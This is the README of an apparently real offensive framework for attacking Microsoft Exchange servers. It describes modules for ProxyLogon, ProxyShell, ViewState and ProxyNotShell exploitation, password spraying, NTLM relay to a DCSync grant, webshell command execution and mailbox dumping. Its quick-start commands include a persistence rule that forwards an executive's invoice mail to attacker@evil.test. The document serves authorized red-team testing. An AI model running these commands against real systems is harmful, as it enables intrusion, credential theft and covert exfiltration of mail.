# ExDumper v2

**Exchange Server attack-surface framework for red team operations.**

ExDumper is a Python framework for Microsoft Exchange Server
(2013 / 2016 / 2019 / SE) engagements: reconnaissance, credential attacks,
CVE exploitation, NTLM coercion and post-exploitation. Every module speaks
the real protocol — EWS SOAP, ECP DDI, MAPI/HTTP, WSMan/PSRP, MS-NLMP, SMTP
— instead of wrapping other tools or simulating traffic.

```
   ______            ____
  / ____/  ______   / __ \__  ______ ___  ____  ___  _____
 / __/ | |/_/ __ \ / / / / / / / __ `__ \/ __ \/ _ \/ ___/
/ /____>  </ /_/ // /_/ / /_/ / / / / / / /_/ /  __/ /
\____/_/|_/ .___//_____/\__,_/_/ /_/ /_/ .___/\___/_/
         /_/                          /_/
```

Version 2.0.0. Unit and mock-Exchange tests pass; what is verified versus
live-untested is recorded in [docs/VALIDATION-STATUS.md](docs/VALIDATION-STATUS.md).

## Highlights

- **Pre-auth exploitation** — ProxyLogon (`CVE-2021-26855` + `CVE-2021-27065`)
  and ProxyShell (`CVE-2021-34473` / `34523` / `31207`) implemented from the
  protocol up, including the SSRF cookie primitives, the forged Common Access
  Token and the PST-encoded MRS export.
- **Post-auth RCE** — `CVE-2020-0688` ECP ViewState deserialization with a
  built-in `TextFormattingRunProperties` gadget generator (no ysoserial.net
  required on Linux).
- **Credential attacks** — protocol-aware validation and lockout-safe spraying
  against OWA, EWS, Autodiscover, ActiveSync and SMTP.
- **Coercion + NTLM relay** — PrivExchange push-subscription coercion with a
  built-in capture listener, plus an HTTP→LDAP relay engine that turns the
  Exchange machine account into a DCSync grant (`WriteDACL` on the domain),
  and HTTP→Exchange relaying for the CVE-2024-21410 class.
- **PSRP deserialization RCE** — ProxyNotShell (`CVE-2022-41040/41082`) and
  OWASSRF (`CVE-2022-41080`) with a pure-Python `XamlReader` gadget.
- **ProxyOracle** — CBC padding oracle that decrypts captured OWA FBA cookies
  back to the plaintext password.
- **Full mailbox operations** — MIME-faithful dump, AQS search, GAL harvest,
  inbox-rule persistence, delegates, OOF, mail sending, PST export and mobile
  device management.
- **PowerShell remoting** — a self-contained WSMan + PSRP client, including the
  `X-Rps-CAT` SSRF transport used by ProxyShell.
- **Evidence-first** — every action writes to a structured workspace (JSON
  state, JSONL evidence, loot) and renders an HTML report.

## Install

```bash
git clone https://github.com/BridgerAlderson/exchange-dumper.git
cd exchange-dumper
python3 -m venv .venv && source .venv/bin/activate
pip install -e .
# optional extras
pip install -e '.[relay]'       # impacket (needed for LDAP relay / DCSync)
pip install -e '.[kerberos]'    # pyspnego Kerberos authentication
```

Python 3.10+ is required. `impacket` is only needed for the LDAP relay and
the DCSync grant; everything else is standard library +
`requests`/`cryptography`/`rich`/`click`.

## Quick start

```bash
# 1. Fingerprint the deployment (build, virtual directories, auth schemes)
exdumper -t https://mail.corp.local --no-verify scan

# 2. Validate a credential across every client-access protocol
exdumper -t https://mail.corp.local -u 'CORP\alice' -p '<password>' validate

# 3. Password spraying with lockout protection
exdumper -t https://mail.corp.local spray --users users.txt --password '<candidate>' --protocol owa --delay 30s

# 4. Pre-auth exploitation
exdumper -t https://mail.corp.local exploit proxylogon --email known@corp.local
exdumper -t https://mail.corp.local exploit proxyshell --email known@corp.local

# 4b. PrivExchange -> LDAP relay -> DCSync grant
exdumper -t https://mail.corp.local -u 'CORP\svc' -p '...' \
  relay --to ldap://dc.corp.local --coerce --action grant-dcsync --grant-user attacker

# 5. Operate the shell
exdumper -t https://mail.corp.local shell info
exdumper -t https://mail.corp.local shell exec 'whoami /all'

# 6. Mailbox access (impersonation or FullAccess delegate)
exdumper -t https://mail.corp.local -u 'CORP\svc' -p '...' --mailbox ceo@corp.local mailbox dump
# with ApplicationImpersonation instead of delegate access:
exdumper -t https://mail.corp.local -u 'CORP\svc' -p '...' --mailbox ceo@corp.local --impersonate mailbox dump
exdumper -t https://mail.corp.local -u 'CORP\svc' -p '...' --mailbox ceo@corp.local mailbox search --query 'subject:wire'
exdumper -t https://mail.corp.local -u 'CORP\svc' -p '...' gal

# 7. Persistence via an inbox rule
exdumper -t https://mail.corp.local -u 'CORP\svc' -p '...' --mailbox ceo@corp.local \
  mailbox rules --action create --name '.' --subject-word invoice --forward-to attacker@evil.test

# 8. Clean up every exploitation artifact (OAB URL, export request, role, shell)
exdumper -t https://mail.corp.local --no-verify cleanup -w results/mail_20261124_201500

# 9. Report
exdumper -o results/mail_20261124_201500 report
```

Global options go **before** the sub-command. `-H/--nt-hash` enables
pass-the-hash for every NTLM session, `--auth basic|kerberos|oauth` switches
the authentication scheme, and `--json` produces machine-readable output for
every command.

## Command map

| Group | Commands |
| --- | --- |
| Recon | `scan`, `autodiscover`, `validate` |
| Credentials | `spray` |
| Directory | `gal` |
| Mailbox | `mailbox folders\|dump\|search\|rules\|delegates\|oof\|send\|export\|devices` |
| Exploits | `exploit proxylogon\|proxyshell\|viewstate\|privexchange\|cve-2023-23397\|proxyoracle\|proxynotshell\|owassrf` |
| Relay | `relay --to ldap://…\|https://…` (coercion, capture, DCSync) |
| Shell | `shell exec\|info\|upload\|download\|remove` |
| PowerShell | `ps <cmdlet> [args]` |
| SMTP | `smtp info\|enum\|relay-test` |
| Cleanup | `cleanup` (restores OAB URL, removes export request/role/draft/shell/marker) |
| Reporting | `report` |

### Recon

`scan` combines the `X-OWA-Version` fingerprint (with body/static-path
fallbacks), TLS inspection, virtual-directory probing with authentication
scheme extraction and build-based CVE hints. `autodiscover` recovers the
LegacyDN, internal URLs, the mailbox server and SRV records.

### Credentials

`spray` validates each attempt against the chosen protocol with a per-user
attempt cap, global failure threshold, jitter and lockout detection. Valid
credentials are written to `loot/valid_credentials.txt` and the evidence log.

### Exploitation

| Module | CVEs | Auth | Output |
| --- | --- | --- | --- |
| `proxylogon` | 2021-26855, 2021-27065 | none | ASPX/JScript shell as `SYSTEM` |
| `proxyshell` | 2021-34473, 2021-34523, 2021-31207 | none | ASPX/JScript shell as `SYSTEM` |
| `viewstate` | 2020-0688 | any mailbox | arbitrary command as `SYSTEM` |
| `privexchange` | design flaw | any mailbox | NetNTLMv2 of the Exchange machine account |
| `cve-2023-23397` | 2023-23397 | any mailbox | NetNTLMv2 of the victim (WebDAV/SMB) |
| `proxyoracle` | 2021-31195, 2021-31196 | captured cookies | plaintext credentials |
| `proxynotshell` | 2022-41040, 2022-41082 | any mailbox | command execution via PSRP |
| `owassrf` | 2022-41080, 2022-41082 | any mailbox | command execution via PSRP |

### Post-exploitation

- `mailbox dump` writes one `.eml` per item (MIME fidelity), extracts
  attachments, and produces `index.json` + `summary.json`.
- `mailbox rules` installs server-side rules that survive password resets
  (forward/redirect/move/mark-read/delete). Hidden FAI rules require MAPI
  `RopModifyRules` and are out of scope — see `docs/reference/post-exploitation.md`.
- `mailbox export` and `mailbox devices` use Exchange PowerShell through the
  built-in PSRP client; `ps` runs any cmdlet (`Get-Mailbox -ResultSize
  Unlimited`, `New-TransportRule`, …).
- Impersonation (`ApplicationImpersonation`) and delegate access
  (`FullAccess`) are both supported. `--mailbox` uses delegate access by
  default; add `--impersonate` to send the `ExchangeImpersonation` header
  instead. `EWSClient.probe_access()` can detect which one the account has.

## Coverage and validation status

| Area | Status |
| --- | --- |
| EWS client (folders, items, MIME, search, rules, delegates, OOF, mail tips, subscriptions, export) | implemented, tested against a mock Exchange |
| NTLMv2 / pass-the-hash / HTTP auth | implemented, validated against the MS-NLMP test vectors |
| ProxyLogon chain | implemented, tested end-to-end against a mock Exchange |
| ViewState payload generation + delivery | implemented, payload verified structurally |
| ProxyShell chain (SSRF, CAT, PSRP, MRS export) | implemented; live check during engagement |
| WSMan/PSRP client | implemented, framing unit-tested |
| PrivExchange coercion + NTLM capture | implemented; live check during engagement |
| ProxyOracle padding oracle | implemented, requires a live OWA endpoint |
| CVE-2023-23397 | implemented, requires a live Outlook victim |
| NTLM relay — HTTP→Exchange | implemented, tested end-to-end against the mock |
| NTLM relay — HTTP→LDAP + DCSync grant | implemented, ACE encoding unit-tested, needs a lab DC |
| Cleanup automation (`cleanup`) | implemented, ProxyLogon cleanup tested against the mock |
| Architecture / security docs | `docs/ARCHITECTURE.md`, `SECURITY.md` |
| ProxyNotShell / OWASSRF PSRP gadget | implemented, gadget structure unit-tested, needs a lab |
| ProxyToken, 2023-2026 authenticated EoP/RCE | catalogued in the dossier, no public exploit code |

`docs/reference/` contains the full protocol reference, the vulnerability
dossier (2020 → November 2026) and the post-exploitation matrix that every
module was built against. `docs/ARCHITECTURE.md` describes the module layout,
request pipeline and extension points; `docs/VALIDATION-STATUS.md` records
what is mock/unit-tested versus live-untested; `docs/LAB-VALIDATION.md` is the
live validation checklist used during engagements.

## Architecture

```
exdumper/
├── core.py         # target/credential model, workspace, console, errors
├── ntlm.py         # MS-NLMP: NTLMv2, pass-the-hash, HTTP auth, capture helpers
├── http.py         # sessions, retries, auth, raw HTTP/1.1 client
├── ews.py          # Exchange Web Services (SOAP)
├── ecp.py          # ECP DDI JSON bridge
├── owa.py          # FBA authentication, explicit logon, versioning
├── autodiscover.py # POX/JSON autodiscover, SRV, redirect probing
├── mapi.py         # MAPI/HTTP Connect (SID primitive)
├── activesync.py   # EAS OPTIONS/version/credential probe
├── smtp.py         # SMTP: AUTH NTLM/LOGIN, RCPT enumeration, relay test
├── recon.py        # fingerprint, vdirs, TLS, build database
├── psrp.py         # WSMan + PowerShell Remoting Protocol
├── dotnet.py       # BinaryFormatter/LosFormatter gadget generation
├── pst.py          # MRS text encoding (ProxyShell export)
├── shell.py        # ASPX/JScript shell client (exec, file transfer)
├── spray.py        # validation + lockout-safe spraying
├── post.py         # mailbox dump/search/GAL/rules/delegates/PS actions
├── report.py       # HTML/JSON engagement report
├── relay.py        # NTLM relay listener -> LDAP / Exchange HTTP
├── exploits/       # proxylogon, proxyshell, viewstate, coerce, proxyoracle,
│                   # proxynotshell/owassrf (PSRP gadget)
└── cli.py          # click command tree
```

## Tests

```bash
pip install -e '.[dev]'
ruff check exdumper tests
pytest -q
pytest --cov=exdumper --cov-report=term-missing   # 58% statements, CI gate 55%
```

The suite covers the MS-NLMP vectors, the .NET serialization layout, PST
encoding, EWS parsing, PSRP framing and a full integration run against an
in-process mock Exchange server (NTLM handshake included) for `scan`,
`validate`, `autodiscover`, `gal`, `mailbox dump`, `mailbox rules`,
`exploit proxylogon` and `exploit viewstate`.

## Library use

```python
from exdumper.core import Target, Credential
from exdumper.http import ExchangeSession
from exdumper.ews import EWSClient

target = Target("https://mail.corp.local", verify=False)
session = ExchangeSession(target, Credential("CORP\\svc", "<password>"))
ews = EWSClient(session, target, mailbox="ceo@corp.local")
for item in ews.find_items("inbox", query="subject:invoice", max_items=20)[0]:
    print(item.received, item.sender, item.subject)
```

## Credits

The exploitation modules follow the public research of Orange Tsai
(DEVCORE), Jang/testanull, praetorian-inc, hausec, Rapid7 Metasploit and the
ZDI CVE-2020-0688 analysis. Reference documents live in `docs/reference/`.

## License

MIT — see [LICENSE](LICENSE). Use only against systems you are authorized to
test.
